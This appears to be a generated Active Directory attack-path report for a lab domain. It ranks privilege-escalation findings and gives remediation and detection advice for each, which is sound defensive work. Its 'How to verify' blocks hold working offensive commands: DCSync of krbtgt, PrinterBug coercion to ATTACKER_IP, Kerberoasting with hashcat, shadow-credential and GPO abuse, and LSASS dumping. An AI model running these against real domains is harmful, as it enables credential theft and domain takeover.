# HorusEye v3.0 — Attack-Path Report

**Domain:** `LUXOR.LAB`  |  **DC:** `None`  |  **Generated:** 2026-12-25 13:55:32

## Summary

| Severity | CRITICAL | HIGH | MEDIUM | LOW | INFO |
|---|---|---|---|---|---|
| Findings | 3 | 11 | 1 | 1 | 0 |

## Quick Wins

Critical or High severity, and a Low-effort fix. Best first: the most users cut off from Tier-0.

1. **Password reset (forcechangepassword): HELPDESK@LUXOR.LAB → SVC-BACKUP@LUXOR.LAB** (HIGH, effort Low)  
   Why critical: Fixing this alone cuts 13 of 64 exposed users off from Tier-0.  
   Why easy: Remove one permission HELPDESK holds on SVC-BACKUP; nothing else depends on it.  
   Do: Remove the password-reset right HELPDESK holds on SVC-BACKUP.

2. **Full control (genericall): SERVER-OPS@LUXOR.LAB → APPLICATIONS@LUXOR.LAB** (HIGH, effort Low)  
   Why critical: On routes to Tier-0 for 46 users; each has another route, so fixing it alone cuts no one off. Combine it with the exposure plan.  
   Why easy: Remove one permission SERVER-OPS holds on APPLICATIONS; nothing else depends on it.  
   Do: Remove the GenericAll permission SERVER-OPS holds on APPLICATIONS.

3. **Property write (genericwrite): HR@LUXOR.LAB → SVC-WEB@LUXOR.LAB** (HIGH, effort Low)  
   Why critical: Not on any current route to Tier-0; fix it so it can't become one.  
   Why easy: Remove one permission HR holds on SVC-WEB; nothing else depends on it.  
   Do: Remove the GenericWrite permission HR holds on SVC-WEB.

4. **AS-REP roastable: DALIA.ELSAYED@LUXOR.LAB** (HIGH, effort Low)  
   Why critical: If DALIA.ELSAYED is compromised, it reaches Tier-0 in 4 steps.  
   Why easy: Turn Kerberos pre-authentication back on for one account.  
   Do: Enable Kerberos pre-authentication: clear 'Do not require Kerberos preauthentication' (DONT_REQ_PREAUTH) on the account.

## Domain Exposure

**64 of 457 users (14%) can reach Tier-0.**

### Fewest changes to reach 0% (5 changes, made together)

| # | Change | Effort | Exposed after |
|---|---|---|---|
| 1 | Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP. | Medium | 50 users |
| 2 | Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE. | Low | 46 users |
| 3 | Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation). | High | 46 users |
| 4 | Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems. | Medium | 37 users |
| 5 | Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems. | Medium | 0 users |

### Biggest single fixes

| Change | Users cut off |
|---|---|
| Remove DESKTOP TEAM from IT-SUPPORT. | 25 |
| Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP. | 14 |
| Remove the password-reset right HELPDESK holds on SVC-BACKUP. | 13 |
| Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE. | 4 |
| Remove ADAM.WAHBA from SERVER-OPS. | 1 |

*Counts enabled users, not Tier-0 accounts. Not modeled: Kerberoastable and AS-REP roastable accounts (they need a crackable password; shown separately as "if cracked"); ADCS ESC5, ESC9, ESC10, ESC12, ESC13, ESC14, ESC16; domain and forest trusts; GPO security filtering and WMI filters; credentials outside Active Directory (scripts, shares, vaults); sessions not seen at collection time.*

## If Cracked

3 roastable accounts lead to Tier-0. Any domain user can request the ticket, so one cracked password exposes all 457 users. 1 of them stays one password away even after the exposure plan is applied.

| Account | Where it leads | Facts | Fix |
|---|---|---|---|
| SVC-SCCM@LUXOR.LAB | Tier-0 itself, still open after the plan | password is 9 years old, never expires, RC4 allowed | Remove SVC-SCCM from DOMAIN ADMINS and give it only the rights its service needs (test with the service owner first). Then clear its adminCount, which Active Directory leaves set. Move SVC-SCCM to a group Managed Service Account, or set a random password of 25 or more characters. Remove the SPN if nothing uses it. |
| SVC-REPORTS@LUXOR.LAB | 3 steps away | password is 6 years old, never expires | Move SVC-REPORTS to a group Managed Service Account, or set a random password of 25 or more characters. Remove the SPN if nothing uses it. |
| DALIA.ELSAYED@LUXOR.LAB | 4 steps away | password is 5 days old | Turn Kerberos pre-authentication back on for DALIA.ELSAYED, then change its password. |

*Not counted as exposure: the directory doesn't say whether a password is weak.*

## Exposure Over Time

393 fewer exposed users since 2026-09-01 (2 collections).

| Collected | Exposed users | % | Critical | High | One password away |
|---|---|---|---|---|---|
| 2026-09-01 | 457 of 457 | 100% | 4 | 10 | 3 |
| 2026-12-01 | 64 of 457 | 14% | 3 | 11 | 3 |

## Findings

### [CRITICAL] DCSync rights: SVC-BACKUP@LUXOR.LAB
*Score 100* · confidence HIGH · T1003.006

**Affected:** `SVC-BACKUP@LUXOR.LAB`

**Evidence (2):**
- `SVC-BACKUP@LUXOR.LAB → LUXOR.LAB` — getchanges (acl)
- `SVC-BACKUP@LUXOR.LAB → LUXOR.LAB` — getchangesall (acl)

Principal holds directory-replication rights (getchanges, getchangesall) on the domain. It can replicate secrets from the DC, including the krbtgt hash, without running code on a Domain Controller.

**Why it is critical:** Fixing this alone cuts 14 of 64 exposed users off from Tier-0.

**Effort: Medium**. SVC-BACKUP is a service account: check nothing it runs needs replication, then remove it.

**What to do:**
- Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP. (effort Medium)
- Remove replication rights (Get-Changes / Get-Changes-All / Get-Changes-In-Filtered-Set) from every principal that is not a Domain Controller or a deliberately Tier-0 group.
- Review the domain root ACL and AdminSDHolder for unexpected grants.
- If abuse is suspected, reset the krbtgt password twice (with replication time between resets).

**How to verify:**
```bash
impacket-secretsdump LUXOR.LAB/SVC-BACKUP@DC_IP -just-dc
impacket-secretsdump LUXOR.LAB/SVC-BACKUP@DC_IP -just-dc-user LUXOR\\krbtgt
```

**Source:** acl | 20261201090000_domains.json | SVC-BACKUP@LUXOR.LAB → LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1584 · confidence HIGH

**Detection:**
- Event 4662 on the domain object with an access GUID of 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2 (DS-Replication-Get-Changes), 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2 (DS-Replication-Get-Changes-All), 89e95b76-444d-4c62-991a-0facbeda640c (DS-Replication-Get-Changes-In-Filtered-Set) from a non-DC account.
- DRSUAPI (DRSGetNCChanges) replication traffic originating from a host that is not a Domain Controller.

### [CRITICAL] Unconstrained delegation: PRINT01.LUXOR.LAB
*Score 85* · confidence HIGH · T1558 T1187

**Affected:** `PRINT01.LUXOR.LAB`

**Evidence (1):**
- `PRINT01.LUXOR.LAB` — TRUSTED_FOR_DELEGATION=true (bloodhound)

Computer 'PRINT01.LUXOR.LAB' is trusted for unconstrained delegation. Coerce a DC to authenticate to it (PrinterBug / PetitPotam) and capture a reusable TGT, including a DC's. Check that this host isn't a domain controller, where the flag is expected.

**Why it is critical:** On routes to Tier-0 for 46 users; each has another route, so fixing it alone cuts no one off. Combine it with the exposure plan.

**Effort: High**. Changes delegation on PRINT01.LUXOR.LAB; services that rely on it can break. Plan and test.

**What to do:**
- Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation). (effort High)
- Replace unconstrained delegation with constrained delegation or resource-based constrained delegation (RBCD).
- Mark privileged accounts 'Account is sensitive and cannot be delegated' and add them to Protected Users.
- Disable the Print Spooler service on Domain Controllers and mitigate coercion vectors (e.g. EFSRPC/PetitPotam RPC filters).
- If this access is needed (`--keep 'PRINT01.LUXOR.LAB->LUXOR.LAB'`), the fewest changes that still cut every user off: Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE.; Remove SERVER-OPS from the local Administrators group on PRINT01.LUXOR.LAB (use Windows LAPS for local admin).; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.; Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.

**How to verify:**
```bash
# capture tickets on PRINT01.LUXOR.LAB, then coerce a DC:
python3 printerbug.py DOMAIN/USER:PASS@DC_IP ATTACKER_IP
impacket-rubeus monitor  # or Rubeus.exe monitor on the host
```

**Source:** bloodhound | PRINT01.LUXOR.LAB · confidence HIGH

**Detection:**
- Event 4624 network logons from Domain Controller machine accounts to non-DC hosts.
- Spooler (MS-RPRN) or EFSRPC calls targeting Domain Controllers from member hosts.

### [CRITICAL] Kerberoastable account: SVC-SCCM@LUXOR.LAB [privileged]
*Score 70* · confidence HIGH · T1558.003

**Affected:** `SVC-SCCM@LUXOR.LAB`

**Evidence (2):**
- `SVC-SCCM@LUXOR.LAB` — hasSPN=true (bloodhound)
- `SVC-SCCM@LUXOR.LAB` — SPN: MSSQLSvc/sccm01.luxor.lab:1433 (bloodhound)

Service account exposes an SPN, so any authenticated user can request a TGS and crack it offline. This account is a member of a Tier-0 group: cracking it is a direct path to Domain Admin. SPNs: MSSQLSvc/sccm01.luxor.lab:1433

**Why it is critical:** SVC-SCCM is itself Tier-0: whoever takes it over is already there.

**Effort: Medium**. Rotate the service account to a long random password or a gMSA; the app must be updated. May break the service, test first.

**What to do:**
- Move services to group Managed Service Accounts (gMSA) so passwords are 120+ random characters and rotate automatically.
- Give any remaining service accounts a random password of 25+ characters.
- Enforce AES-only Kerberos encryption (msDS-SupportedEncryptionTypes) and disable RC4 so tickets are far harder to crack.
- Remove service accounts from privileged groups; never put an SPN on a Tier-0 account.

**How to verify:**
```bash
impacket-GetUserSPNs LUXOR.LAB/USER:PASS -dc-ip DC_IP -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash wordlist.txt -r rules/best64.rule
```

**Source:** bloodhound | SVC-SCCM@LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1102 · confidence HIGH

**Detection:**
- Event 4769 (Kerberos service ticket requested) with Ticket Encryption Type 0x17 (RC4) for a service account.
- A single account requesting TGS tickets for many SPNs in a short window.
- Deploy a honeypot account with an SPN and alert on any 4769 for it.

### [HIGH] Full control (genericall): SERVER-OPS@LUXOR.LAB → APPLICATIONS@LUXOR.LAB
*Score 71* · confidence HIGH · T1098 T1078.002

**Affected:** `SERVER-OPS@LUXOR.LAB → APPLICATIONS@LUXOR.LAB`

**Evidence (1):**
- `SERVER-OPS@LUXOR.LAB → APPLICATIONS@LUXOR.LAB` — genericall (acl)

SERVER-OPS@LUXOR.LAB has full control (GenericAll) over APPLICATIONS@LUXOR.LAB. Abusable to pivot toward higher-value objects.

**Why it is critical:** On routes to Tier-0 for 46 users; each has another route, so fixing it alone cuts no one off. Combine it with the exposure plan.

**Effort: Low** · **Quick Win #2**. Remove one permission SERVER-OPS holds on APPLICATIONS; nothing else depends on it.

**What to do:**
- Remove the GenericAll permission SERVER-OPS holds on APPLICATIONS. (effort Low)
- Remove the excessive ACE from the principal and apply least privilege on the target object.
- Treat any write/owner/control right over Tier-0 objects as Tier-0 itself: restrict it to Tier-0 admins.
- Never grant control rights to broad groups (Everyone, Authenticated Users, Domain Users).
- Audit delegated permissions on OUs and AdminSDHolder on a schedule.

**How to verify:**
```bash
# take ownership / grant rights over APPLICATIONS, then abuse (targeted kerberoast or shadow creds)
certipy shadow auto -u USER@LUXOR.LAB -p PASS -account APPLICATIONS
```

**Source:** acl | 20261201090000_ous.json | SERVER-OPS@LUXOR.LAB → APPLICATIONS@LUXOR.LAB · confidence HIGH

**Detection:**
- Event 5136 (directory object modified) on nTSecurityDescriptor, member, servicePrincipalName or msDS-KeyCredentialLink.
- Event 4724 (password reset by another account) and 4738 (user account changed).
- Events 4728 / 4732 / 4756 (member added to a security-enabled group).

### [HIGH] Password reset (forcechangepassword): HELPDESK@LUXOR.LAB → SVC-BACKUP@LUXOR.LAB
*Score 71* · confidence HIGH · T1098 T1078.002

**Affected:** `HELPDESK@LUXOR.LAB → SVC-BACKUP@LUXOR.LAB`

**Evidence (1):**
- `HELPDESK@LUXOR.LAB → SVC-BACKUP@LUXOR.LAB` — forcechangepassword (acl)

HELPDESK@LUXOR.LAB has password reset (ForceChangePassword) over SVC-BACKUP@LUXOR.LAB. Abusable to pivot toward higher-value objects.

**Why it is critical:** Fixing this alone cuts 13 of 64 exposed users off from Tier-0.

**Effort: Low** · **Quick Win #1**. Remove one permission HELPDESK holds on SVC-BACKUP; nothing else depends on it.

**What to do:**
- Remove the password-reset right HELPDESK holds on SVC-BACKUP. (effort Low)
- Remove the excessive ACE from the principal and apply least privilege on the target object.
- Treat any write/owner/control right over Tier-0 objects as Tier-0 itself: restrict it to Tier-0 admins.
- Never grant control rights to broad groups (Everyone, Authenticated Users, Domain Users).
- Audit delegated permissions on OUs and AdminSDHolder on a schedule.
- If this access is needed (`--keep 'HELPDESK@LUXOR.LAB->SVC-BACKUP@LUXOR.LAB'`), the fewest changes that still cut every user off: Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE.; Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation).; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.; Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.

**How to verify:**
```bash
net rpc password "SVC-BACKUP" -U LUXOR.LAB/USER%PASS -S DC_IP
```

**Source:** acl | 20261201090000_users.json | HELPDESK@LUXOR.LAB → SVC-BACKUP@LUXOR.LAB · confidence HIGH

**Detection:**
- Event 5136 (directory object modified) on nTSecurityDescriptor, member, servicePrincipalName or msDS-KeyCredentialLink.
- Event 4724 (password reset by another account) and 4738 (user account changed).
- Events 4728 / 4732 / 4756 (member added to a security-enabled group).

### [HIGH] Property write (genericwrite): HR@LUXOR.LAB → SVC-WEB@LUXOR.LAB
*Score 71* · confidence HIGH · T1098 T1078.002

**Affected:** `HR@LUXOR.LAB → SVC-WEB@LUXOR.LAB`

**Evidence (1):**
- `HR@LUXOR.LAB → SVC-WEB@LUXOR.LAB` — genericwrite (acl)

HR@LUXOR.LAB has property write (GenericWrite) over SVC-WEB@LUXOR.LAB. Abusable to pivot toward higher-value objects.

**Why it is critical:** Not on any current route to Tier-0; fix it so it can't become one.

**Effort: Low** · **Quick Win #3**. Remove one permission HR holds on SVC-WEB; nothing else depends on it.

**What to do:**
- Remove the GenericWrite permission HR holds on SVC-WEB. (effort Low)
- Remove the excessive ACE from the principal and apply least privilege on the target object.
- Treat any write/owner/control right over Tier-0 objects as Tier-0 itself: restrict it to Tier-0 admins.
- Never grant control rights to broad groups (Everyone, Authenticated Users, Domain Users).
- Audit delegated permissions on OUs and AdminSDHolder on a schedule.

**How to verify:**
```bash
# take ownership / grant rights over SVC-WEB, then abuse (targeted kerberoast or shadow creds)
certipy shadow auto -u USER@LUXOR.LAB -p PASS -account SVC-WEB
```

**Source:** acl | 20261201090000_users.json | HR@LUXOR.LAB → SVC-WEB@LUXOR.LAB · confidence HIGH

**Detection:**
- Event 5136 (directory object modified) on nTSecurityDescriptor, member, servicePrincipalName or msDS-KeyCredentialLink.
- Event 4724 (password reset by another account) and 4738 (user account changed).
- Events 4728 / 4732 / 4756 (member added to a security-enabled group).

### [HIGH] Broad local admin: IT-SUPPORT@LUXOR.LAB on 160 hosts
*Score 68* · confidence HIGH · T1550.002

**Affected:** `IT-SUPPORT@LUXOR.LAB`

**Evidence (160):**
- `IT-SUPPORT@LUXOR.LAB → WS-0001.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0002.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0003.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0004.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0005.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0006.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0007.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0008.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0009.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0010.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0011.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0012.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0013.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0014.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0015.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0016.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0017.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0018.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0019.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0020.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0021.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0022.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0023.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0024.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0025.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0026.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0027.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0028.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0029.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0030.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0031.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0032.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0033.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0034.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0035.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0036.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0037.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0038.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0039.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0040.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0041.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0042.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0043.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0044.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0045.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0046.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0047.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0048.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0049.LUXOR.LAB` — AdminTo (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0050.LUXOR.LAB` — AdminTo (bloodhound)
- *+110 more*

IT-SUPPORT@LUXOR.LAB is a local administrator on 160 hosts (e.g. WS-0001.LUXOR.LAB, WS-0002.LUXOR.LAB, WS-0003.LUXOR.LAB, WS-0004.LUXOR.LAB, WS-0005.LUXOR.LAB). Admin rights this wide let one compromised account reach credentials cached across the whole fleet.

**Why it is critical:** Fixing this alone cuts 37 of 64 exposed users off from Tier-0.

**Effort: High**. 160 separate changes (for example, one per host); plan a rollout.

**What to do:**
- Remove IT-SUPPORT from the local Administrators group on WS-0001.LUXOR.LAB (use Windows LAPS for local admin). (effort Low)
- Remove IT-SUPPORT from the local Administrators group on WS-0002.LUXOR.LAB (use Windows LAPS for local admin). (effort Low)
- Remove IT-SUPPORT from the local Administrators group on WS-0003.LUXOR.LAB (use Windows LAPS for local admin). (effort Low)
- Remove IT-SUPPORT from the local Administrators group on WS-0004.LUXOR.LAB (use Windows LAPS for local admin). (effort Low)
- Remove IT-SUPPORT from the local Administrators group on WS-0005.LUXOR.LAB (use Windows LAPS for local admin). (effort Low)
- …and 155 more of the same kind.
- Deploy Windows LAPS so every machine has a unique, rotated local administrator password.
- Remove standing local-admin rights; use just-in-time elevation.
- Restrict or disable NTLM where possible and enable Credential Guard.
- If this access is needed (`--keep 'IT-SUPPORT@LUXOR.LAB->WS-0001.LUXOR.LAB'`), the fewest changes that still cut every user off: Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE.; Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation).; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.; Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.

**How to verify:**
```bash
# confirm on a sample host (defender check):
Get-LocalGroupMember -Group Administrators
```

**Source:** bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0001.LUXOR.LAB; bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0002.LUXOR.LAB; bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0003.LUXOR.LAB; bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0004.LUXOR.LAB; bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0005.LUXOR.LAB (+15 more) · confidence HIGH

**Detection:**
- Event 4624 Logon Type 3 using NTLM from an unexpected source.
- One account authenticating to many hosts within minutes (lateral-movement fan-out).

### [HIGH] Writable GPO: GPO-EDITORS@LUXOR.LAB → DC SECURITY BASELINE@LUXOR.LAB
*Score 64* · confidence HIGH · T1484.001

**Affected:** `GPO-EDITORS@LUXOR.LAB → DC SECURITY BASELINE@LUXOR.LAB`

**Evidence (1):**
- `GPO-EDITORS@LUXOR.LAB → DC SECURITY BASELINE@LUXOR.LAB` — genericwrite (acl)

GPO-EDITORS@LUXOR.LAB can modify GPO 'DC SECURITY BASELINE@LUXOR.LAB'. Editing the GPO pushes attacker-controlled policy (scheduled task, immediate task, local-admin membership) to every linked computer or user.

**Why it is critical:** Fixing this alone cuts 4 of 64 exposed users off from Tier-0.

**Effort: Medium**. Removes GPO edit rights from a group; confirm who manages this GPO first.

**What to do:**
- Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE. (effort Low)
- Restrict GPO edit/owner rights to Tier-0 administrators.
- Review delegated permissions on every GPO linked to servers, DCs or admin workstations.
- Version-control and alert on GPO changes.
- If this access is needed (`--keep 'GPO-EDITORS@LUXOR.LAB->DC SECURITY BASELINE@LUXOR.LAB'`), the fewest changes that still cut every user off: Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove JANA.LABIB from GPO-EDITORS.; Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation).; Remove RAMI.TAWFIK from GPO-EDITORS.; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.; Remove SVC-REPORTS from GPO-EDITORS.; Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove ZEYAD.BADAWI from GPO-EDITORS.

**How to verify:**
```bash
# enumerate links, then abuse with pyGPOAbuse / SharpGPOAbuse
pygpoabuse.py LUXOR.LAB/USER:PASS -gpo-id '<GUID>' -command 'whoami'
```

**Source:** acl | 20261201090000_gpos.json | GPO-EDITORS@LUXOR.LAB → DC SECURITY BASELINE@LUXOR.LAB · confidence HIGH

**Detection:**
- Event 5136 on groupPolicyContainer objects (gPCFileSysPath, versionNumber).
- Event 5145 / file auditing for writes under SYSVOL\Policies (e.g. ScheduledTasks.xml).

### [HIGH] Privileged session: ADM-KARIM@LUXOR.LAB on APP01.LUXOR.LAB
*Score 60* · confidence MEDIUM · T1003.001 T1078.002

**Affected:** `ADM-KARIM@LUXOR.LAB@APP01.LUXOR.LAB`

**Evidence (1):**
- `ADM-KARIM@LUXOR.LAB@APP01.LUXOR.LAB` — HasSession (bloodhound)

Tier-0 principal ADM-KARIM@LUXOR.LAB has a session on APP01.LUXOR.LAB. Local admin on APP01.LUXOR.LAB means that credential can be dumped from memory and reused.

**Why it is critical:** On routes to Tier-0 for 46 users; each has another route, so fixing it alone cuts no one off. Combine it with the exposure plan.

**Effort: Medium**. Changes how ADM-KARIM works: sign out of APP01.LUXOR.LAB, and enforce tiering with a deny-logon policy.

**What to do:**
- Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems. (effort Medium)
- Enforce a tiered admin model: Tier-0 accounts only log on to Tier-0 systems (use Privileged Access Workstations).
- Add administrators to Protected Users and enable LSA protection (RunAsPPL) and Credential Guard.
- Log off stale admin sessions on member servers and workstations.
- If this access is needed (`--keep 'APP01.LUXOR.LAB->ADM-KARIM@LUXOR.LAB'`), the fewest changes that still cut every user off: Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE.; Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation).; Remove the GenericAll permission SERVER-OPS holds on APPLICATIONS.; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.; Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.

**How to verify:**
```bash
# with local admin on APP01.LUXOR.LAB, dump LSASS and extract ADM-KARIM@LUXOR.LAB's secret
nxc smb APP01.LUXOR.LAB -u USER -p PASS --lsa
```

**Source:** bloodhound | ADM-KARIM@LUXOR.LAB@APP01.LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1101 · confidence MEDIUM

**Detection:**
- Event 4624 logons by Tier-0 accounts on non-Tier-0 hosts.
- Process access to lsass.exe (Sysmon Event 10) on hosts where admins are logged on.

### [HIGH] Privileged session: ADM-NOUR@LUXOR.LAB on WS-0042.LUXOR.LAB
*Score 60* · confidence MEDIUM · T1003.001 T1078.002

**Affected:** `ADM-NOUR@LUXOR.LAB@WS-0042.LUXOR.LAB`

**Evidence (2):**
- `ADM-NOUR@LUXOR.LAB@WS-0042.LUXOR.LAB` — HasSession (bloodhound)
- `IT-SUPPORT@LUXOR.LAB → WS-0042.LUXOR.LAB` — AdminTo (bloodhound)

Tier-0 principal ADM-NOUR@LUXOR.LAB has a session on WS-0042.LUXOR.LAB. Local admin on WS-0042.LUXOR.LAB means that credential can be dumped from memory and reused. Non-Tier-0 principals with local admin there: IT-SUPPORT@LUXOR.LAB.

**Why it is critical:** On routes to Tier-0 for 46 users; each has another route, so fixing it alone cuts no one off. Combine it with the exposure plan.

**Effort: Medium**. Changes how ADM-NOUR works: sign out of WS-0042.LUXOR.LAB, and enforce tiering with a deny-logon policy.

**What to do:**
- Keep ADM-NOUR off WS-0042.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems. (effort Medium)
- Enforce a tiered admin model: Tier-0 accounts only log on to Tier-0 systems (use Privileged Access Workstations).
- Add administrators to Protected Users and enable LSA protection (RunAsPPL) and Credential Guard.
- Log off stale admin sessions on member servers and workstations.
- If this access is needed (`--keep 'WS-0042.LUXOR.LAB->ADM-NOUR@LUXOR.LAB'`), the fewest changes that still cut every user off: Keep ADM-KARIM off APP01.LUXOR.LAB: Tier-0 accounts should only sign in to Tier-0 systems.; Remove the GenericWrite permission GPO-EDITORS holds on DC SECURITY BASELINE.; Remove IT-SUPPORT from the local Administrators group on WS-0042.LUXOR.LAB (use Windows LAPS for local admin).; Disable unconstrained delegation on PRINT01.LUXOR.LAB (use constrained or resource-based delegation).; Remove replication rights (Get-Changes / Get-Changes-All) from SVC-BACKUP.

**How to verify:**
```bash
# with local admin on WS-0042.LUXOR.LAB, dump LSASS and extract ADM-NOUR@LUXOR.LAB's secret
nxc smb WS-0042.LUXOR.LAB -u USER -p PASS --lsa
```

**Source:** bloodhound | ADM-NOUR@LUXOR.LAB@WS-0042.LUXOR.LAB | S-1-5-21-3141592653-2718281828-1618033988-1100; bloodhound | IT-SUPPORT@LUXOR.LAB → WS-0042.LUXOR.LAB · confidence MEDIUM

**Detection:**
- Event 4624 logons by Tier-0 accounts on non-Tier-0 hosts.
- Process access to lsass.exe (Sysmon Event 10) on hosts where admins are logged on.

